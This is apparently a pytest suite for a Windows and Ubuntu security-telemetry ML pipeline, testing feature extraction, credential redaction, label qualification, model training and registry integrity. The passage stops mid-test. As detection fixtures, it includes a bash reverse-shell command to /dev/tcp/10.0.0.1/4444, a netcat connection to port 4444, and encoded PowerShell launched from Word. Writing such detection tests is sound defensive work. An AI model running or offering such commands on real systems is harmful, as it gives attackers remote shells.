"""
Phase 3D Native Cross-Platform ML Automated Verification Suite (WP 3D-1 .. 3D-5, 3D-7).
Covers Windows & Ubuntu extraction parity, leakage prevention, label qualification,
Isolation Forest, supervised XGBoost, model registry integrity, and drift gating.
"""

from __future__ import annotations

from dataclasses import replace
from datetime import datetime, timezone
import hashlib
import json
import os
from pathlib import Path
import subprocess
import sys
from typing import Any, Dict, List

import pytest

from ml.native_ml import (
    UBUNTU_NATIVE_MODEL_INPUT_COLUMNS,
    UBUNTU_NATIVE_SCHEMA_VERSION,
    WINDOWS_NATIVE_MODEL_INPUT_COLUMNS,
    WINDOWS_NATIVE_SCHEMA_VERSION,
    ArtifactIntegrityError,
    IsolationForestConfig,
    LabelCategory,
    LifecycleState,
    NativeModelRegistry,
    NativeScenarioLabel,
    NativeXGBoostConfig,
    PhysicalSessionSpec,
    QualificationPolicy,
    QualificationStatus,
    UbuntuNativeFeatureExtractor,
    WindowsNativeFeatureExtractor,
    audit_actual_repo_collections,
    backup_sqlite_readonly,
    build_native_dataset,
    build_physical_acceptance_manifest,
    chronological_split_native,
    collect_source_provenance,
    compute_source_fingerprint_sha256,
    evaluate_drift_and_review_gate,
    qualify_native_dataset,
    redact_linux_cmdline,
    redact_sensitive_cli,
    run_physical_capture_workflow,
    sign_manifest_hmac,
    train_native_isolation_forest,
    train_native_xgboost,
)


def _iso(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=timezone.utc).isoformat().replace("+00:00", "Z")


def _synthetic_cli_pair(flag: str, sep: str = " ", label: str = "fixture_val") -> str:
    """Build an unambiguously synthetic non-credential CLI argument fixture for redaction tests."""
    return f"{flag}{sep}synthetic_{label}_placeholder"


def _win_event(
    eid: str,
    ts: float,
    win_eid: int,
    *,
    host: str = "WIN-HOST-1",
    agent: str = "agt-win-1",
    ip: str | None = "203.0.113.10",
    user: str | None = "alice",
    domain: str = "CORP",
    channel: str = "Security",
    proc: str | None = None,
    cmd: str | None = None,
    parent: str | None = None,
    dst_ip: str | None = None,
    dns_query: str | None = None,
    dns_ent: float | None = None,
    det_type: str | None = None,
) -> Dict[str, Any]:
    ev_type = "windows_security_event"
    if win_eid == 1:
        ev_type = "windows_process_event"
    elif win_eid == 3:
        ev_type = "windows_network_event"
    elif win_eid == 22:
        ev_type = "windows_dns_event"
    evidence: Dict[str, Any] = {
        "windows_event_id": win_eid,
        "record_id": abs(hash(eid)) % 100000 + 1,
        "log_name": channel,
        "channel_epoch": 1,
        "logon_type": 3 if win_eid in (4624, 4625) else None,
        "target_user": user,
        "target_domain": domain,
    }
    if proc:
        evidence["process_name"] = proc
    if cmd:
        evidence["command_line"] = cmd
    if parent:
        evidence["parent_process_name"] = parent
    if dst_ip:
        evidence["destination_ip"] = dst_ip
        evidence["destination_port"] = 443
    if dns_query:
        evidence["query_name"] = dns_query
        evidence["dns_max_label_entropy"] = dns_ent
    return {
        "event_id": eid,
        "timestamp": _iso(ts),
        "agent_id": agent,
        "hostname": host,
        "os": "Windows",
        "event_type": ev_type,
        "source_ip": ip,
        "username": user,
        "severity": "medium" if det_type else "low",
        "detection_type": det_type,
        "confidence": 0.9 if det_type else None,
        "evidence": evidence,
    }


def _ubu_event(
    eid: str,
    ts: float,
    *,
    host: str = "UBU-HOST-1",
    agent: str = "agt-ubu-1",
    event_type: str = "linux_auth_event",
    subtype: str = "ssh_login_success",
    auth_status: str = "accepted",
    ip: str | None = "198.51.100.25",
    user: str | None = "ubuntu",
    proc: str = "sshd",
    cmdline: str = "",
    remote_port: int | None = None,
    state: str = "ESTABLISHED",
    det_type: str | None = None,
) -> Dict[str, Any]:
    return {
        "event_id": eid,
        "timestamp": _iso(ts),
        "agent_id": agent,
        "hostname": host,
        "os": "Linux",
        "event_type": event_type,
        "source_ip": ip,
        "username": user,
        "severity": "high" if det_type else "low",
        "detection_type": det_type,
        "confidence": 0.9 if det_type else None,
        "evidence": {
            "record_id": abs(hash(eid)) % 100000 + 1,
            "channel": "auth.log" if event_type == "linux_auth_event" else "proc",
            "channel_epoch": 1,
            "event_subtype": subtype,
            "auth_status": auth_status,
            "process": proc,
            "process_name": proc,
            "cmdline": cmdline,
            "exe_accessible": True,
            "remote_ip": ip if event_type == "linux_network_socket" else None,
            "remote_port": remote_port,
            "state": state,
            "port": 22 if "ssh" in subtype else None,
        },
    }


def _generate_supervised_multi_host_stream(os_name: str, base_t: float = 1_700_500_000.0):
    """Build multi-host 3-block chronological stream (>= 1000s embargo between train/val/test)."""
    events: List[Dict[str, Any]] = []
    scenarios: List[NativeScenarioLabel] = []
    blocks = [
        ("train", base_t, 32, 20),
        ("val", base_t + 2600.0, 10, 6),
        ("test", base_t + 5200.0, 8, 6),
    ]
    idx = 0
    for split_name, t_start, n_ben, n_att in blocks:
        for h_idx, host_suffix in enumerate(("H1", "H2")):
            host = f"{os_name.upper()}-{host_suffix}"
            agent = f"agt-{os_name}-{h_idx + 1}"
            # Warm-up 1 event 950s before scored window
            warm_t = t_start - 950.0 if split_name == "train" else t_start - 950.0
            # Keep train warmup strictly inside train window so val/test keep >=900s gap
            if split_name == "train":
                w_ts = t_start - 950.0
            else:
                w_ts = t_start + float(h_idx) * 2.0
            if os_name == "windows":
                events.append(_win_event(f"{split_name}_{h_idx}_warm_{idx}", w_ts, 4624, host=host, agent=agent))
            else:
                events.append(_ubu_event(f"{split_name}_{h_idx}_warm_{idx}", w_ts, host=host, agent=agent))
            idx += 1

        # Benign samples across both hosts
        b_start = t_start + 50.0
        for i in range(n_ben):
            ts = b_start + i * 10.0
            h_idx = i % 2
            host = f"{os_name.upper()}-{['H1', 'H2'][h_idx]}"
            agent = f"agt-{os_name}-{h_idx + 1}"
            if os_name == "windows":
                events.append(_win_event(f"ben_{split_name}_{i}", ts, 4624, host=host, agent=agent, ip="198.51.100.10"))
                if i == 0:
                    events.append(
                        _win_event(
                            f"ben_{split_name}_proc",
                            ts + 1.0,
                            1,
                            host=host,
                            agent=agent,
                            ip=None,
                            channel="Sysmon",
                            proc="C:\\Windows\\System32\\svchost.exe",
                            cmd="svchost.exe -k netsvcs",
                        )
                    )
            else:
                events.append(_ubu_event(f"ben_{split_name}_{i}", ts, host=host, agent=agent, ip="198.51.100.10"))
                if i == 0:
                    events.append(
                        _ubu_event(
                            f"ben_{split_name}_proc",
                            ts + 1.0,
                            host=host,
                            agent=agent,
                            event_type="linux_process_event",
                            proc="systemd-journald",
                            cmdline="/lib/systemd/systemd-journald",
                        )
                    )
        scenarios.append(
            NativeScenarioLabel(
                scenario_id=f"sc_{split_name}_benign",
                os_name=os_name,
                start_epoch=t_start - 960.0 if split_name == "train" else t_start,
                end_epoch=b_start + n_ben * 10.0 + 5.0,
                label_category=LabelCategory.VERIFIED_BENIGN,
                label_source="controlled_lab_benign_session",
                telemetry_origin="authorized_controlled_test",
            )
        )

        # Attack samples across both hosts
        a_start = b_start + n_ben * 10.0 + 30.0
        for i in range(n_att):
            ts = a_start + i * 3.0
            h_idx = i % 2
            host = f"{os_name.upper()}-{['H1', 'H2'][h_idx]}"
            agent = f"agt-{os_name}-{h_idx + 1}"
            if os_name == "windows":
                events.append(
                    _win_event(
                        f"atk_{split_name}_{i}",
                        ts,
                        4625,
                        host=host,
                        agent=agent,
                        ip="203.0.113.99",
                        user=f"adm_{i}",
                    )
                )
            else:
                events.append(
                    _ubu_event(
                        f"atk_{split_name}_{i}",
                        ts,
                        host=host,
                        agent=agent,
                        subtype="ssh_invalid_user",
                        auth_status="failed",
                        ip="203.0.113.99",
                        user=f"root_{i}",
                    )
                )
        scenarios.append(
            NativeScenarioLabel(
                scenario_id=f"sc_{split_name}_attack",
                os_name=os_name,
                start_epoch=a_start - 1.0,
                end_epoch=a_start + n_att * 3.0 + 5.0,
                label_category=LabelCategory.VERIFIED_POSITIVE,
                label_source="controlled_lab_red_team_session",
                telemetry_origin="authorized_controlled_test",
            )
        )

    return events, scenarios


class TestNativeFeatureExtractionAndParity:
    def test_windows_multi_source_redaction_causality_and_masks(self):
        ext = WindowsNativeFeatureExtractor()
        t0 = 1_700_000_000.0
        sample_win_cli = (
            f"cmd.exe {_synthetic_cli_pair('--password', ' ', 'win_pw_01')} "
            f"{_synthetic_cli_pair('-p', ' ', 'win_tok_01')}"
        )
        redacted_win = redact_sensitive_cli(sample_win_cli)
        assert redacted_win == "cmd.exe --password=[REDACTED] -p=[REDACTED]"
        assert "synthetic_win_pw_01_placeholder" not in redacted_win
        assert "synthetic_win_tok_01_placeholder" not in redacted_win

        # Cold start: 4625 at t0 -> rolling features unavailable
        v0 = ext.process_event(_win_event("w0", t0, 4625))
        assert v0.feature_schema_version == WINDOWS_NATIVE_SCHEMA_VERSION
        assert tuple(v0.to_ordered_feature_dict().keys()) == WINDOWS_NATIVE_MODEL_INPUT_COLUMNS
        assert v0.availability_flags["win_fail_1m_available"] == 0
        assert v0.unavailable_reasons["win_fail_1m"] == "INSUFFICIENT_HISTORICAL_COVERAGE"
        assert v0.unavailable_reasons["win_dns_max_entropy"] == "SOURCE_FAMILY_NOT_SYSMON_DNS"

        # 950s later: privilege event 4672 + Sysmon process + Sysmon DNS
        # Note: w0 at t0 is 950s old (>900s), so only w_fail1 at t0+920s is inside [t-900, t)
        ext.process_event(_win_event("w_priv", t0 + 910.0, 4672))
        ext.process_event(_win_event("w_fail1", t0 + 920.0, 4625))
        v_succ = ext.process_event(_win_event("w_succ", t0 + 950.0, 4624))
        assert v_succ.availability_flags["win_fail_15m_available"] == 1
        assert v_succ.feature_values["win_fail_15m"] == 1.0
        assert v_succ.feature_values["win_fail_1m"] == 1.0
        assert v_succ.feature_values["win_priv_acct_ops_15m"] == 1.0

        v_proc = ext.process_event(
            _win_event(
                "w_proc",
                t0 + 960.0,
                1,
                proc="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                parent="winword.exe",
                cmd="powershell.exe -EncodedCommand AAAA " + _synthetic_cli_pair("--token", " ", "win_cmd_01"),
                channel="Sysmon",
            )
        )
        assert v_proc.event_family == "sysmon_proc"
        assert v_proc.feature_values["win_suspicious_proc_meta"] == 2.0
        assert v_proc.feature_values["win_new_proc_15m"] == 1.0
        assert v_proc.feature_values["win_fail_1m"] is None

        v_dns = ext.process_event(
            _win_event("w_dns", t0 + 970.0, 22, dns_query="aabbccddeeff.bad.example", dns_ent=4.25, channel="Sysmon")
        )
        assert v_dns.feature_values["win_dns_max_entropy"] == pytest.approx(4.25)

    def test_ubuntu_multi_source_redaction_duplicates_late_and_parity(self):
        t0 = 1_700_050_000.0
        sample_ubu_cli = (
            f"curl {_synthetic_cli_pair('--token', '=', 'ubu_tok_01')} "
            f"{_synthetic_cli_pair('-p', ' ', 'ubu_pw_01')} https://x"
        )
        redacted_ubu = redact_linux_cmdline(sample_ubu_cli)
        assert redacted_ubu == "curl --token=[REDACTED] -p=[REDACTED] https://x"
        assert "synthetic_ubu_tok_01_placeholder" not in redacted_ubu
        assert "synthetic_ubu_pw_01_placeholder" not in redacted_ubu

        events = [
            _ubu_event("u0", t0, subtype="ssh_login_success", auth_status="accepted"),
            _ubu_event("u1", t0 + 920.0, subtype="ssh_login_failure", auth_status="failed"),
            _ubu_event("u2", t0 + 930.0, subtype="sudo_auth_failure", auth_status="failed", proc="sudo"),
            _ubu_event(
                "u3",
                t0 + 940.0,
                event_type="linux_process_event",
                proc="bash",
                cmdline="bash -i >& /dev/tcp/10.0.0.1/4444 " + _synthetic_cli_pair("--password", "=", "ubu_bash_01"),
            ),
            _ubu_event(
                "u4",
                t0 + 950.0,
                event_type="linux_network_socket",
                proc="nc",
                ip="198.51.100.77",
                remote_port=4444,
                state="ESTABLISHED",
            ),
        ]

        # Online replay
        online_ext = UbuntuNativeFeatureExtractor()
        online_vecs = [online_ext.process_event(e) for e in events]
        assert tuple(online_vecs[-1].to_ordered_feature_dict().keys()) == UBUNTU_NATIVE_MODEL_INPUT_COLUMNS
        assert online_vecs[3].feature_values["ubu_suspicious_cmd_flags"] == 2.0
        assert online_vecs[4].feature_values["ubu_suspicious_port_flag"] == 1.0

        # Offline shuffled replay must match bit-for-bit
        offline_recs = build_native_dataset("ubuntu", list(reversed(events)))
        for on_v, off_r in zip(online_vecs, offline_recs):
            assert on_v.to_ordered_feature_dict() == off_r.ordered_features

        # Duplicate and late handling
        dup = online_ext.process_event(events[-1])
        assert dup.can_predict is False
        assert dup.unavailable_reasons["ubu_prior_detections_15m"] == "DUPLICATE_EVENT"
        late = online_ext.process_event(_ubu_event("u_late", t0 + 500.0))
        assert late.can_predict is False
        assert late.unavailable_reasons["ubu_prior_detections_15m"] == "LATE_OUT_OF_ORDER_EVENT"

    def test_real_normalizer_contract_to_extractor_parity_ties_isolation_and_epochs(self, tmp_path):
        repo_root = Path(__file__).resolve().parents[2]
        t0 = 1_700_200_000.0

        # Normalize genuine raw telemetry via real component normalizers in isolated subprocesses
        win_script = f"""
import json, logging, os, sys
os.environ['EXECUTION_MODE'] = 'TEST'
os.environ['DATA_DIR'] = {json.dumps(str(tmp_path / 'win_data'))}
sys.path.insert(0, {json.dumps(str(repo_root / 'windows-telemetry'))})
from core.agent_identity import AgentIdentity
from normalizer.windows_event_normalizer import WindowsEventNormalizer

id_mgr = AgentIdentity({json.dumps(str(tmp_path / 'win_data'))})
norm = WindowsEventNormalizer(id_mgr, logging.getLogger('win_norm'))
raw_events = [
    {{'timestamp': {_iso(t0 - 1000.0)!r}, 'record_id': 0, 'event_id': 4624, 'log_name': 'Security', 'computer': 'WIN-REAL-A', 'source_ip': '198.51.100.10', 'target_user': 'alice', 'logon_type': 3, 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0)!r}, 'record_id': 1, 'event_id': 4625, 'log_name': 'Security', 'computer': 'WIN-REAL-A', 'source_ip': '203.0.113.40', 'target_user': 'alice', 'logon_type': 3, 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0 + 10.0)!r}, 'record_id': 2, 'event_id': 4624, 'log_name': 'Security', 'computer': 'WIN-REAL-A', 'source_ip': '203.0.113.40', 'target_user': 'alice', 'logon_type': 3, 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0 + 20.0)!r}, 'record_id': 3, 'event_id': 4672, 'log_name': 'Security', 'computer': 'WIN-REAL-A', 'target_user': 'alice', 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0 + 30.0)!r}, 'record_id': 4, 'event_id': 1, 'log_name': 'Sysmon', 'provider': 'Microsoft-Windows-Sysmon', 'computer': 'WIN-REAL-A', 'process_name': 'C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe', 'parent_process_name': 'winword.exe', 'command_line': {json.dumps("powershell.exe -EncodedCommand ZQBjAGgAbwA= " + _synthetic_cli_pair("--password", " ", "win_norm_01"))}, 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0 + 40.0)!r}, 'record_id': 5, 'event_id': 3, 'log_name': 'Sysmon', 'provider': 'Microsoft-Windows-Sysmon', 'computer': 'WIN-REAL-A', 'process_name': 'powershell.exe', 'destination_ip': '198.51.100.77', 'destination_port': 4444, 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0 + 50.0)!r}, 'record_id': 6, 'event_id': 22, 'log_name': 'Sysmon', 'provider': 'Microsoft-Windows-Sysmon', 'computer': 'WIN-REAL-A', 'query_name': 'deadbeefcafe01.bad.example', 'channel_epoch': 1}},
    {{'timestamp': {_iso(t0 + 60.0)!r}, 'record_id': 1, 'event_id': 4625, 'log_name': 'Security', 'computer': 'WIN-REAL-A', 'source_ip': '203.0.113.40', 'target_user': 'alice', 'logon_type': 3, 'channel_epoch': 2}},
]
out = [norm.normalize(r, epoch=r['channel_epoch']) for r in raw_events]
print(json.dumps(out))
"""
        ubu_script = f"""
import json, logging, os, sys
os.environ['DATA_DIR'] = {json.dumps(str(tmp_path / 'ubu_data'))}
sys.path.insert(0, {json.dumps(str(repo_root / 'ubuntu-telemetry'))})
from core.agent_identity import AgentIdentity
from normalizer.ubuntu_event_normalizer import UbuntuEventNormalizer

id_mgr = AgentIdentity({json.dumps(str(tmp_path / 'ubu_data'))})
norm = UbuntuEventNormalizer(id_mgr, logging.getLogger('ubu_norm'))
ev1 = norm.normalize({{'hostname': 'ubu-real-a', 'timestamp': {_iso(t0)!r}, 'record_id': 10, 'event_subtype': 'ssh_login_failure', 'auth_status': 'failed', 'source_ip': '203.0.113.80', 'username': 'ubuntu', 'process': 'sshd'}}, source_name='auth.log', epoch=1)
ev2 = norm.normalize_process_event({{'hostname': 'ubu-real-a', 'timestamp': {_iso(t0 + 15.0)!r}, 'record_id': 11, 'name': 'bash', 'cmdline': {json.dumps("bash -i " + _synthetic_cli_pair("--token", " ", "ubu_norm_01"))}, 'username': 'ubuntu'}}, source_name='proc_snapshot', epoch=1)
ev3 = norm.normalize_network_event({{'hostname': 'ubu-real-a', 'timestamp': {_iso(t0 + 30.0)!r}, 'record_id': 12, 'protocol': 'tcp', 'local_ip': '10.0.0.5', 'local_port': 51000, 'remote_ip': '198.51.100.88', 'remote_port': 4444, 'state': 'ESTABLISHED', 'process_name': 'nc'}}, source_name='net_proc', epoch=2)
print(json.dumps([ev1, ev2, ev3]))
"""
        win_proc = subprocess.run([sys.executable, "-c", win_script], capture_output=True, text=True)
        assert win_proc.returncode == 0, f"Windows normalizer failed: {win_proc.stderr}"
        ubu_proc = subprocess.run([sys.executable, "-c", ubu_script], capture_output=True, text=True)
        assert ubu_proc.returncode == 0, f"Ubuntu normalizer failed: {ubu_proc.stderr}"
        win_norm = json.loads(win_proc.stdout)
        ubu_norm = json.loads(ubu_proc.stdout)

        # Windows parity + epoch transition continuity + cross-host isolation + ties
        w_ext = WindowsNativeFeatureExtractor()
        w_vecs = [w_ext.process_event(e) for e in win_norm]
        assert w_vecs[2].feature_values["win_fail_1m"] == 1.0  # 4624 sees preceding 4625 after 1000s warmup
        assert w_vecs[3].feature_values["win_succ_1m"] is None  # 4672 is priv family, auth rate features gated off
        assert w_vecs[4].feature_values["win_suspicious_proc_meta"] >= 2.0  # ps + encoded + word parent
        assert w_vecs[5].event_family == "sysmon_net"
        assert w_vecs[6].feature_values["win_dns_max_entropy"] > 2.5
        # Epoch 2 transition preserves same host history in window without zeroing/corrupting
        assert w_vecs[7].channel_epoch == 2
        assert w_vecs[7].feature_values["win_succ_1m"] == 1.0
        assert w_vecs[7].feature_values["win_priv_acct_ops_15m"] == 1.0

        # Cross-host state isolation: fresh host WIN-REAL-B stays in cold start regardless of WIN-REAL-A warmup
        cold_b = w_ext.process_event(_win_event("warm-b", t0, 4624, host="WIN-REAL-B", agent="agt-win-b"))
        assert cold_b.availability_flags["win_fail_1m_available"] == 0
        assert cold_b.feature_values["win_fail_1m"] is None
        # Timestamp ties [t-W, t) must exclude tied peer even after WIN-REAL-B is warmed up
        tie_a = _win_event("tie-a", t0 + 120.0, 4625, host="WIN-REAL-B", agent="agt-win-b")
        tie_b = _win_event("tie-b", t0 + 120.0, 4625, host="WIN-REAL-B", agent="agt-win-b")
        va = w_ext.process_event(tie_a)
        vb = w_ext.process_event(tie_b)
        assert va.feature_values["win_fail_1m"] == 0.0
        assert vb.feature_values["win_fail_1m"] == 0.0  # Tied timestamp excluded (< t)

        # Ubuntu parity + online/offline equality
        u_ext = UbuntuNativeFeatureExtractor()
        u_vecs = [u_ext.process_event(e) for e in ubu_norm]
        assert u_vecs[1].event_family == "proc"
        assert u_vecs[1].feature_values["ubu_suspicious_cmd_flags"] >= 1.0
        assert u_vecs[2].event_family == "net_socket"
        assert u_vecs[2].feature_values["ubu_suspicious_port_flag"] == 1.0
        assert u_vecs[2].channel_epoch == 2
        off_ubu = build_native_dataset("ubuntu", list(reversed(ubu_norm)))
        for on_v, off_r in zip(u_vecs, off_ubu):
            assert on_v.to_ordered_feature_dict() == off_r.ordered_features


class TestQualificationAndActualRepoAudit:
    def test_rejects_rule_derived_labels_and_separates_background_from_benign(self):
        with pytest.raises(ValueError, match="Circular rule-derived"):
            NativeScenarioLabel(
                scenario_id="bad",
                os_name="windows",
                start_epoch=0.0,
                end_epoch=10.0,
                label_category=LabelCategory.VERIFIED_POSITIVE,
                label_source="windows_bruteforce_rule triggered",
                telemetry_origin="authorized_controlled_test",
            )

        t0 = 1_700_100_000.0
        ev_bg = _win_event("bg1", t0, 4624)
        recs = build_native_dataset("windows", [ev_bg], scenarios=[])
        assert recs[0].label_category == LabelCategory.UNLABELED_BACKGROUND.value
        assert recs[0].label is None

        rep = qualify_native_dataset(recs, "windows", task_type="supervised")
        assert rep.status == QualificationStatus.NOT_QUALIFIED.value
        assert "zero_independently_labeled_records" in rep.deficiencies

    def test_event_type_and_rule_output_cannot_manufacture_ground_truth_labels(self):
        with pytest.raises(ValueError, match="Event-type"):
            NativeScenarioLabel(
                scenario_id="bad_4624",
                os_name="windows",
                start_epoch=0.0,
                end_epoch=10.0,
                label_category=LabelCategory.VERIFIED_BENIGN,
                label_source="windows_event_4624_logon",
                telemetry_origin="authorized_controlled_test",
                independent_evidence_ref="doc://session1",
            )
        with pytest.raises(ValueError, match="Event-type"):
            NativeScenarioLabel(
                scenario_id="bad_ssh",
                os_name="ubuntu",
                start_epoch=0.0,
                end_epoch=10.0,
                label_category=LabelCategory.VERIFIED_BENIGN,
                label_source="ssh_login_success",
                telemetry_origin="authorized_controlled_test",
                independent_evidence_ref="doc://session2",
            )

        t0 = 1_700_110_000.0
        recs = build_native_dataset(
            "windows",
            [
                _win_event("e_4624", t0, 4624),
                _win_event("e_rule_hit", t0 + 5.0, 4625, det_type="windows_bruteforce_rule"),
            ],
            scenarios=[],
        )
        assert all(r.label_category == LabelCategory.UNLABELED_BACKGROUND.value for r in recs)
        assert all(r.label is None for r in recs)

    def test_actual_repository_collections_report_truthful_non_qualification(self):
        repo_root = Path(__file__).resolve().parents[2]
        audit = audit_actual_repo_collections(repo_root)
        win_sup = audit["windows_pilot_supervised"]
        win_base = audit["windows_pilot_baseline"]
        ubu_sup = audit["ubuntu_native_supervised"]
        assert win_sup["status"] == "NOT_QUALIFIED"
        assert "zero_independently_labeled_records" in win_sup["deficiencies"]
        pilot_exists = (
            repo_root / "ml" / "data" / "pilot_read_only" / "raw" / "security_auth_host_baseline_01.jsonl"
        ).is_file()
        if pilot_exists:
            assert win_sup["label_category_counts"] == {"UNLABELED_BACKGROUND": 1153}
        else:
            assert win_sup["total_records"] == 0
            assert "no_predictable_records" in win_sup["deficiencies"]
        assert win_base["status"] == "NOT_QUALIFIED"
        assert "zero_verified_benign_baseline_records" in win_base["deficiencies"]
        assert ubu_sup["status"] == "NOT_QUALIFIED"
        assert "no_predictable_records" in ubu_sup["deficiencies"]


class TestModelsRegistryIntegrityAndDriftGating:
    def test_iforest_fails_closed_for_insufficient_scenario_blocks_and_embargo(self, tmp_path):
        events, scenarios = _generate_supervised_multi_host_stream("windows")
        records = build_native_dataset("windows", events, scenarios)
        benign_records = [
            r
            for r in records
            if r.can_predict and r.label_category == LabelCategory.VERIFIED_BENIGN.value
        ]
        two_blocks = [
            r for r in benign_records if r.scenario_id in {"sc_train_benign", "sc_val_benign"}
        ]

        insufficient = chronological_split_native(two_blocks, embargo_seconds=900.0)
        assert insufficient["sufficient_3way"] is False
        assert insufficient["val"] == []
        assert insufficient["test"] == []

        embargo_conflict = chronological_split_native(
            benign_records,
            embargo_seconds=1_000_000_000.0,
        )
        assert embargo_conflict["sufficient_3way"] is False
        assert embargo_conflict["val"] == []
        assert embargo_conflict["test"] == []
        assert embargo_conflict["embargo_dropped"]

        policy = QualificationPolicy(
            min_baseline_rows=1,
            min_time_span_seconds=1.0,
            embargo_seconds=900.0,
        )
        result = train_native_isolation_forest(
            two_blocks,
            tmp_path / "insufficient_iforest",
            IsolationForestConfig(os_name="windows", n_estimators=5),
            qualification_policy=policy,
        )
        assert result.status == "NOT_QUALIFIED"
        assert result.model_path is None
        assert "evaluation_report" not in result.manifest
        assert any("insufficient_baseline_3way_split" in item for item in result.manifest["deficiencies"])

    @pytest.mark.parametrize("os_name", ["windows", "ubuntu"])
    def test_iforest_xgboost_registry_integrity_and_promotion_gates(self, tmp_path, os_name):
        events, scenarios = _generate_supervised_multi_host_stream(os_name)
        records = build_native_dataset(os_name, events, scenarios)

        # Embargoed split verification
        split = chronological_split_native(records, embargo_seconds=900.0)
        assert split["sufficient_3way"] is True
        assert max(r.observed_epoch for r in split["train"]) + 900.0 <= min(r.observed_epoch for r in split["val"])
        assert max(r.observed_epoch for r in split["val"]) + 900.0 <= min(r.observed_epoch for r in split["test"])

        pol = QualificationPolicy(
            min_baseline_rows=10,
            min_supervised_positives_per_split=4,
            min_supervised_benign_per_split=6,
            min_distinct_hosts_supervised=2,
            min_time_span_seconds=900.0,
            embargo_seconds=900.0,
        )

        # 1. Isolation Forest train + manifest + verification
        if_dir = tmp_path / f"{os_name}_iforest"
        if_res = train_native_isolation_forest(
            records,
            if_dir,
            IsolationForestConfig(os_name=os_name, n_estimators=25),
            qualification_policy=pol,
        )
        assert if_res.status == "QUALIFIED"
        assert if_res.manifest_path and if_res.manifest_path.is_file()
        assert if_res.manifest["evaluation_report"]["inference_ms_per_row"] >= 0.0
        benign_records = [
            r
            for r in records
            if r.can_predict and r.label_category == LabelCategory.VERIFIED_BENIGN.value
        ]
        benign_split = chronological_split_native(benign_records, embargo_seconds=pol.embargo_seconds)
        assert benign_split["sufficient_3way"] is True
        train_ids = {r.source_event_id for r in benign_split["train"]}
        val_ids = {r.source_event_id for r in benign_split["val"]}
        test_ids = {r.source_event_id for r in benign_split["test"]}
        assert train_ids.isdisjoint(val_ids)
        assert train_ids.isdisjoint(test_ids)
        assert val_ids.isdisjoint(test_ids)
        duplicate = replace(
            benign_split["train"][0],
            observed_epoch=benign_split["test"][0].observed_epoch,
            scenario_id=benign_split["test"][0].scenario_id,
        )
        duplicate_split = chronological_split_native(
            [*benign_records, duplicate],
            embargo_seconds=pol.embargo_seconds,
        )
        assert duplicate_split["sufficient_3way"] is False
        assert "Duplicate source event IDs" in duplicate_split["reason"]
        evaluation = if_res.manifest["evaluation_report"]
        assert evaluation["train_distribution"]["count"] == len(benign_split["train"])
        assert evaluation["val_distribution"]["count"] == len(benign_split["val"])
        assert evaluation["test_distribution"]["count"] == len(benign_split["test"])

        # 2. Supervised XGBoost train + manifest + evaluation metrics
        xgb_dir = tmp_path / f"{os_name}_xgb"
        xgb_res = train_native_xgboost(
            records,
            xgb_dir,
            NativeXGBoostConfig(os_name=os_name, n_estimators=25, max_depth=3),
            qualification_policy=pol,
        )
        assert xgb_res.status == "QUALIFIED"
        eval_rep = xgb_res.manifest["evaluation_report"]
        assert "xgboost_test" in eval_rep and "rule_baseline_test" in eval_rep
        assert len(eval_rep["per_host_test"]) == 2
        assert eval_rep["inference_ms_per_row"] >= 0.0
        assert eval_rep["process_rss_mb"] > 0.0
        assert eval_rep["artifact_size_bytes"] > 0
        assert "warm_per_record_ms" in eval_rep["resource_profile"]
        assert xgb_res.manifest["contains_synthetic_or_simulated"] is False

        # 3. Registry registration, cryptographic tamper rejection, HMAC verification, and governed promotion
        reg = NativeModelRegistry(tmp_path / "registry")
        reg.register_model(xgb_res.manifest_path)

        # Cannot jump directly SHADOW -> APPROVED
        with pytest.raises(ArtifactIntegrityError, match="Disallowed lifecycle transition"):
            reg.promote_model(
                xgb_res.manifest["model_id"],
                "1.0.0",
                LifecycleState.APPROVED,
                approved_by="owner",
                reason="skip test",
                evidence_ref="ref",
            )

        # Valid step-by-step promotion: SHADOW -> REVIEW_REQUIRED -> QUALIFIED -> APPROVED
        reg.promote_model(xgb_res.manifest["model_id"], "1.0.0", LifecycleState.REVIEW_REQUIRED, "reviewer", "drift review", "rev://1")
        reg.promote_model(xgb_res.manifest["model_id"], "1.0.0", LifecycleState.QUALIFIED, "reviewer", "metrics met", "eval://1")
        approved = reg.promote_model(xgb_res.manifest["model_id"], "1.0.0", LifecycleState.APPROVED, "owner", "approved", "signoff://1")
        assert approved["lifecycle_state"] == "APPROVED"

        loaded = reg.load_verified_model(xgb_res.manifest_path, expected_os=os_name, min_execution_mode="production")
        score, _, _, contribs = loaded.score_feature_dict(records[-1].ordered_features)
        assert 0.0 <= score <= 1.0
        assert len(contribs) > 0

        # Corrupt model bytes -> ArtifactIntegrityError fail-closed
        xgb_res.model_path.write_bytes(xgb_res.model_path.read_bytes() + b"\x00")
        with pytest.raises(ArtifactIntegrityError, match="SHA-256 mismatch"):
            reg.load_verified_model(xgb_res.manifest_path, expected_os=os_name, min_execution_mode="shadow")

    def test_synthetic_fixture_model_refuses_training_and_hmac_manifest_gate(self, tmp_path, monkeypatch):
        events, scenarios = _generate_supervised_multi_host_stream("windows")
        syn_scenarios = [
            NativeScenarioLabel(
                scenario_id=s.scenario_id,
                os_name=s.os_name,
                start_epoch=s.start_epoch,
                end_epoch=s.end_epoch,
                label_category=s.label_category,
                label_source=s.label_source,
                telemetry_origin="simulated_test_fixture",
                independent_evidence_ref="fixture://synthetic",
            )
            for s in scenarios
        ]
        records = build_native_dataset("windows", events, syn_scenarios)
        # Default strict policy must reject synthetic fixtures -> NOT_QUALIFIED
        strict_res = train_native_xgboost(
            records,
            tmp_path / "syn_xgb_strict",
            NativeXGBoostConfig(os_name="windows", n_estimators=20, max_depth=3),
            qualification_policy=QualificationPolicy(
                min_baseline_rows=10,
                min_supervised_positives_per_split=4,
                min_supervised_benign_per_split=6,
                min_distinct_hosts_supervised=2,
                min_time_span_seconds=900.0,
                embargo_seconds=900.0,
            ),
        )
        assert strict_res.status == "NOT_QUALIFIED"
        assert strict_res.manifest["contains_synthetic_or_simulated"] is True

        # Experimental mode must not train on synthetic fixtures.
        pol = QualificationPolicy(
            min_baseline_rows=10,
            min_supervised_positives_per_split=4,
